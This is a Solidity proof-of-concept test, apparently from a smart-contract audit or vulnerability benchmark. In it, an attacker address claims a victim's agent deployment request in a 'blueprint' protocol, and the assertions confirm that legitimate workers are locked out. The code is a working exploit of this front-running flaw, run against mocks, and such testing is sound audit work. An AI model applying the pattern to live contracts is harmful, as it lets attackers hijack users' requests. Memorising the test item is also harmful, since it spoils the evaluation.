// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_509_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        nft.mint(victim, 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 targetReq = _createTarget(victim);
        bytes32 controlReq = _createControl();
        _runProbes(targetReq, controlReq, attacker);
    }

    function _createTarget(address victim) internal returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithNFT(
            projectId, "base64Proposal", dummyAddress, "serverURL", 1
        );
    }

    function _createControl() internal returns (bytes32) {
        bytes32 controlProject = bytes32(uint256(0xC0FFEE));
        address controlUser = address(0xCAFE);
        vm.prank(controlUser);
        return blueprint.createProjectIDAndDeploymentRequest(
            controlProject, "base64Proposal2", "serverURL2"
        );
    }

    function _runProbes(bytes32 targetReq, bytes32 controlReq, address attacker) internal {
        address worker2 = address(0x2222);
        address worker3 = address(0x3333);
        bytes32 controlProject = bytes32(uint256(0xC0FFEE));

        vm.prank(worker2);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature(
                "submitDeploymentRequest(bytes32,bytes32)", controlProject, controlReq
            )
        );
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, targetReq);

        vm.prank(worker3);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature(
                "submitDeploymentRequest(bytes32,bytes32)", projectId, targetReq
            )
        );
        assertFalse(okAfter, "after probe succeeded");

        (, address worker) = blueprint.requestDeploymentStatus(targetReq);
        assertEq(worker, attacker, "worker not attacker");
    }
}
